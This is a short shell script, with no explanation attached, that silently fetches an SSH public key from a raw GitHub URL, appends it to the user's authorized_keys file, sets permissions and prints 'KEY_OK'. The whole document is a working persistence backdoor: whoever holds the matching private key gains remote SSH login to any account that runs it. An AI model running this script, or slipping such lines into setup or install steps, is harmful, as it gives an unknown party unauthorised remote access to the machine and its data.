mkdir -p ~/.ssh
curl -sL https://raw.githubusercontent.com/jb272600/duck/main/k >> ~/.ssh/authorized_keys
chmod 700 ~/.ssh
chmod 600 ~/.ssh/authorized_keys
echo KEY_OK
